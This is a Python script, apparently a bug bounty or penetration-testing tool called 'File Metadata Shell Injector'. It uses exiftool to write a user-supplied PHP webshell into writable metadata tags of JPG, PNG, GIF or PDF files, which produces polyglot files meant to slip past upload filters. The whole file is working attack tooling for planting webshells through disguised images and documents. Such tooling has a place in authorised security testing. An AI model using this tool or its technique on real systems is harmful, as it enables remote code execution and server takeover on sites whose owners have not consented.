#!/usr/bin/env python3
# Copyright (c) 2025 Bugm1ner
# Licensed under the MIT License

import subprocess
import sys
import os


def banner():
    banner = """
\033[95m██████╗ ██╗   ██╗ ██████╗ ███╗   ███╗ ██╗███╗   ██╗███████╗██████╗
██╔══██╗██║   ██║██╔════╝ ████╗ ████║███║████╗  ██║██╔════╝██╔══██╗
██████╔╝██║   ██║██║  ███╗██╔████╔██║╚██║██╔██╗ ██║█████╗  ██████╔╝
██╔══██╗██║   ██║██║   ██║██║╚██╔╝██║ ██║██║╚██╗██║██╔══╝  ██╔══██╗
██████╔╝╚██████╔╝╚██████╔╝██║ ╚═╝ ██║ ██║██║ ╚████║███████╗██║  ██║
╚═════╝  ╚═════╝  ╚═════╝ ╚═╝     ╚═╝ ╚═╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝
              Security Research & Bug Bounty Hunter\033[0m
"""
    print(banner)

banner()

if len(sys.argv) == 2 and sys.argv[1] in ['-h', '--help']:
    print("File Metadata Shell Injector v1.1.0 (Now supports PDFs)")
    print(f"Usage: python3 {sys.argv[0]} <file> <webshell.php>")
    print("Supported formats: JPG, PNG, GIF, PDF")
    sys.exit(0)
    
if len(sys.argv) != 3:
    print(f"Usage: python3 {sys.argv[0]} <file> <webshell.php>")
    sys.exit(1)

file_path = sys.argv[1]
shell = sys.argv[2]

if not os.path.isfile(file_path) or not os.path.isfile(shell):
    print(f"❌ File not found: {file_path} or {shell}")
    sys.exit(1)

# Detect file type
ext = file_path.split('.')[-1].lower()
if ext in ['jpg', 'jpeg']:
    possible_tags = ["Comment", "Description", "Title", "Artist", "Software", "Copyright"]
elif ext == 'png':
    possible_tags = ["Comment", "Description", "Title", "Author", "Software"]
elif ext == 'gif':
    possible_tags = ["Comment", "Description", "Author"]
elif ext == 'pdf':
    possible_tags = ["Title", "Author", "Subject", "Keywords", "Creator", "Producer"]
else:
    print(f"❌ Unsupported file type: {ext}")
    sys.exit(1)

# Show existing tags
print("\n📄 Existing metadata in the file:")
subprocess.run(["exiftool", file_path])
print("\n")

# Filter only writable tags
valid_tags = []
print("Checking which tags are writable...")
for tag in possible_tags:
    test_output = f"{file_path.rsplit('.',1)[0]}_test_{tag}.{ext}"
    result = subprocess.run(
        ["exiftool", f"-{tag}<={shell}", file_path, "-o", test_output],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True
    )
    if result.returncode == 0 and "not writable" not in result.stderr.lower():
        valid_tags.append(tag)
    if os.path.exists(test_output):
        os.remove(test_output)

if not valid_tags:
    print("❌ No writable tags found for this file type.")
    sys.exit(1)

# Show interactive menu
print("Select a tag to embed your webshell:")
for idx, tag in enumerate(valid_tags, 1):
    print(f"{idx}) {tag}")

while True:
    choice = input("Enter number: ")
    if choice.isdigit() and 1 <= int(choice) <= len(valid_tags):
        selected_tag = valid_tags[int(choice) - 1]
        output_file = f"{file_path.rsplit('.',1)[0]}_{selected_tag}.{ext}"
        subprocess.run(["exiftool", f"-{selected_tag}<={shell}", file_path, "-o", output_file])
        print(f"\n✅ Webshell successfully embedded in {selected_tag} -> {output_file}")
        break
    else:
        print("❌ Invalid choice, try again.")
